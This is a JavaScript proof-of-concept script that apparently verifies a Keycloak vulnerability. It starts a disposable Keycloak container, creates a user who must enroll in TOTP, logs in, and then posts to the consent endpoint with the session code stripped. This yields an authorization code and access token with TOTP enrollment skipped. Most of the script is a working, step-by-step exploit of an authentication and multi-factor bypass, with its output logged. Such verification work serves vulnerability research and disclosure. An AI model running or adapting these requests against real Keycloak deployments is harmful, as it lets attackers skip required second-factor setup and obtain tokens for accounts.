import { spawnSync } from "node:child_process";
import { networkInterfaces } from "node:os";

const image = "quay.io/keycloak/keycloak:26.8.3";
const suffix = process.pid;
const containerName = `tla-verify-keycloak-consent-${suffix}`;
const networkName = `tla-verify-keycloak-consent-net-${suffix}`;
const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = Number(process.env.KEYCLOAK_PORT ?? 34480);
const base = `http://${hostAddress}:${port}`;
const adminPassword = "TlaVerifyAdmin!2026";
const realm = "tla-cve133221-realm";
const clientId = "tla-victim-app";
const redirectUri = `http://${hostAddress}:34999/callback`;
const username = "victim";
const password = "VictimVerifyPass!2026";

const docker = (args, allowFailure = false) => {
  const result = spawnSync("docker", args, { encoding: "utf8", timeout: 180000 });
  if (result.status !== 0 && !allowFailure) {
    throw new Error(`docker ${args.join(" ")} failed: ${result.stderr || result.stdout}`);
  }
  return result.stdout.trim();
};

const imageDigest = docker(["image", "inspect", image, "--format", "{{index .RepoDigests 0}}"]);
const imageCreated = docker(["image", "inspect", image, "--format", "{{.Created}}"]);

const decodeHtml = (text) =>
  text
    .replaceAll("&amp;", "&")
    .replaceAll("&quot;", '"')
    .replaceAll("&#x27;", "'")
    .replaceAll("&#39;", "'")
    .replaceAll("&lt;", "<")
    .replaceAll("&gt;", ">");

const parseForm = (html, actionFragment) => {
  for (const match of html.matchAll(/<form([^>]*)>([\s\S]*?)<\/form>/gi)) {
    const actionMatch = /action="([^"]*)"/i.exec(match[1]);
    const action = actionMatch ? decodeHtml(actionMatch[1]) : "";
    if (!action.includes(actionFragment)) continue;
    const inputs = {};
    for (const inputMatch of match[2].matchAll(/<input([^>]*)>/gi)) {
      const nameMatch = /name="([^"]*)"/i.exec(inputMatch[1]);
      const valueMatch = /value="([^"]*)"/i.exec(inputMatch[1]);
      if (nameMatch) {
        inputs[decodeHtml(nameMatch[1])] = valueMatch ? decodeHtml(valueMatch[1]) : "";
      }
    }
    return { action, inputs };
  }
  return null;
};

class CookieJar {
  constructor() {
    this.cookies = new Map();
  }
  add(response) {
    for (const header of response.headers.getSetCookie()) {
      const pair = header.split(";")[0];
      const index = pair.indexOf("=");
      if (index > 0) this.cookies.set(pair.slice(0, index), pair.slice(index + 1));
    }
  }
  header() {
    return [...this.cookies].map(([key, value]) => `${key}=${value}`).join("; ");
  }
}

const request = async (jar, url, options = {}, maxRedirects = 12) => {
  let currentUrl = url;
  let currentOptions = { ...options };
  for (let attempt = 0; attempt <= maxRedirects; attempt += 1) {
    const headers = new Headers(currentOptions.headers);
    if (jar.header()) headers.set("Cookie", jar.header());
    const response = await fetch(currentUrl, {
      ...currentOptions,
      headers,
      redirect: "manual",
    });
    jar.add(response);
    const location = response.headers.get("location");
    if (response.status >= 300 && response.status < 400 && location && attempt < maxRedirects) {
      currentUrl = new URL(location, currentUrl).href;
      if (
        response.status === 303 ||
        ((response.status === 301 || response.status === 302) &&
          currentOptions.method !== undefined)
      ) {
        currentOptions = { method: "GET" };
      }
      continue;
    }
    return { response, url: currentUrl };
  }
  throw new Error("too many redirects");
};

const adminRequest = async (adminToken, method, path, body) => {
  const headers = { Authorization: `Bearer ${adminToken}` };
  if (body !== undefined) headers["Content-Type"] = "application/json";
  return fetch(`${base}${path}`, {
    method,
    headers,
    body: body === undefined ? undefined : JSON.stringify(body),
  });
};

let started = false;
try {
  docker(["network", "create", networkName]);
  docker([
    "run",
    "-d",
    "--name",
    containerName,
    "--network",
    networkName,
    "-p",
    `${hostAddress}:${port}:8080`,
    "-e",
    "KC_BOOTSTRAP_ADMIN_USERNAME=admin",
    "-e",
    `KC_BOOTSTRAP_ADMIN_PASSWORD=${adminPassword}`,
    image,
    "start-dev",
    "--http-port=8080",
    "--http-host=0.0.0.0",
  ]);
  started = true;

  let adminToken = "";
  const deadline = Date.now() + 180000;
  while (Date.now() < deadline) {
    try {
      const tokenResponse = await fetch(`${base}/realms/master/protocol/openid-connect/token`, {
        method: "POST",
        headers: { "Content-Type": "application/x-www-form-urlencoded" },
        body: new URLSearchParams({
          grant_type: "password",
          client_id: "admin-cli",
          username: "admin",
          password: adminPassword,
        }),
      });
      if (tokenResponse.status === 200) {
        adminToken = (await tokenResponse.json()).access_token;
        break;
      }
    } catch {}
    await new Promise((resolveWait) => setTimeout(resolveWait, 1000));
  }
  if (!adminToken) throw new Error("Keycloak did not become ready");

  console.log(`image=${imageDigest} created=${imageCreated}`);
  console.log(`keycloak listening=${base}`);

  let response = await adminRequest(adminToken, "POST", "/admin/realms", {
    realm,
    enabled: true,
    resetPasswordAllowed: true,
  });
  console.log(`setup: create realm=${response.status}`);
  response = await adminRequest(adminToken, "POST", `/admin/realms/${realm}/clients`, {
    clientId,
    enabled: true,
    protocol: "openid-connect",
    publicClient: true,
    standardFlowEnabled: true,
    directAccessGrantsEnabled: false,
    redirectUris: [redirectUri],
    webOrigins: [],
  });
  console.log(`setup: create client=${response.status}`);
  response = await adminRequest(adminToken, "POST", `/admin/realms/${realm}/users`, {
    username,
    enabled: true,
    emailVerified: true,
    firstName: "Victim",
    lastName: "User",
    email: "victim@example.test",
    requiredActions: ["CONFIGURE_TOTP"],
  });
  console.log(`setup: create user requiredActions=['CONFIGURE_TOTP']=${response.status}`);
  const userId = response.headers.get("location").split("/").pop();
  response = await adminRequest(
    adminToken,
    "PUT",
    `/admin/realms/${realm}/users/${userId}/reset-password`,
    { type: "password", value: password, temporary: false },
  );
  const credentialsBefore = await (
    await adminRequest(adminToken, "GET", `/admin/realms/${realm}/users/${userId}/credentials`)
  ).json();
  console.log(
    `baseline: TOTP credentials before login=${credentialsBefore.filter((entry) => entry.type === "otp").length}`,
  );

  const browser = new CookieJar();
  const authUrl = `${base}/realms/${realm}/protocol/openid-connect/auth?${new URLSearchParams({
    client_id: clientId,
    response_type: "code",
    scope: "openid",
    redirect_uri: redirectUri,
  })}`;
  let page = await request(browser, authUrl);
  console.log(`step1: GET authorization endpoint status=${page.response.status}`);
  const loginForm = parseForm(await page.response.text(), "login-actions");
  if (!loginForm) throw new Error("login form not found");
  const loginBody = new URLSearchParams(loginForm.inputs);
  loginBody.set("username", username);
  loginBody.set("password", password);
  page = await request(browser, loginForm.action, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: loginBody.toString(),
  });
  console.log(`step2: POST username/password status=${page.response.status} url=${page.url}`);
  const requiredForm = parseForm(await page.response.text(), "required-action");
  if (!requiredForm) throw new Error("required action form not found");
  console.log(
    `step3: pending required action page shown, execution=CONFIGURE_TOTP, inputs=${JSON.stringify(Object.keys(requiredForm.inputs).sort())}`,
  );
  const parsed = new URL(requiredForm.action);
  parsed.searchParams.delete("session_code");
  parsed.pathname = parsed.pathname.replace(
    "/login-actions/required-action",
    "/login-actions/consent",
  );
  const consentUrl = parsed.href;
  console.log(`step4: POST consent without session_code -> ${consentUrl}`);
  const bypass = await fetch(consentUrl, {
    method: "POST",
    headers: {
      "Content-Type": "application/x-www-form-urlencoded",
      Cookie: browser.header(),
    },
    body: "",
    redirect: "manual",
  });
  browser.add(bypass);
  console.log(`step5: consent response status=${bypass.status}`);
  const location = bypass.headers.get("location");
  console.log(`step6: Location=${location}`);
  if (!location || !location.includes("code=")) throw new Error("no authorization code issued");
  const code = new URL(location).searchParams.get("code");
  const tokenResponse = await fetch(`${base}/realms/${realm}/protocol/openid-connect/token`, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams({
      grant_type: "authorization_code",
      client_id: clientId,
      code,
      redirect_uri: redirectUri,
    }),
  });
  console.log(`step7: authorization code exchange status=${tokenResponse.status}`);
  const tokenJson = await tokenResponse.json();
  const payload = JSON.parse(
    Buffer.from(tokenJson.access_token.split(".")[1], "base64url").toString(),
  );
  console.log(
    `step8: access token issued for username=${payload.preferred_username} acr=${payload.acr}`,
  );
  const userAfter = await (
    await adminRequest(adminToken, "GET", `/admin/realms/${realm}/users/${userId}`)
  ).json();
  const credentialsAfter = await (
    await adminRequest(adminToken, "GET", `/admin/realms/${realm}/users/${userId}/credentials`)
  ).json();
  const otpCredentials = credentialsAfter.filter((entry) => entry.type === "otp");
  console.log(
    `step9: user requiredActions after bypass=${JSON.stringify(userAfter.requiredActions)} otp_credentials=${otpCredentials.length}`,
  );
  console.log("RESULT: bypass confirmed");
  if (
    !tokenJson.access_token ||
    !userAfter.requiredActions?.includes("CONFIGURE_TOTP") ||
    otpCredentials.length !== 0
  ) {
    throw new Error("required action bypass not confirmed");
  }
} finally {
  if (started) docker(["rm", "-f", containerName], true);
  docker(["network", "rm", networkName], true);
}
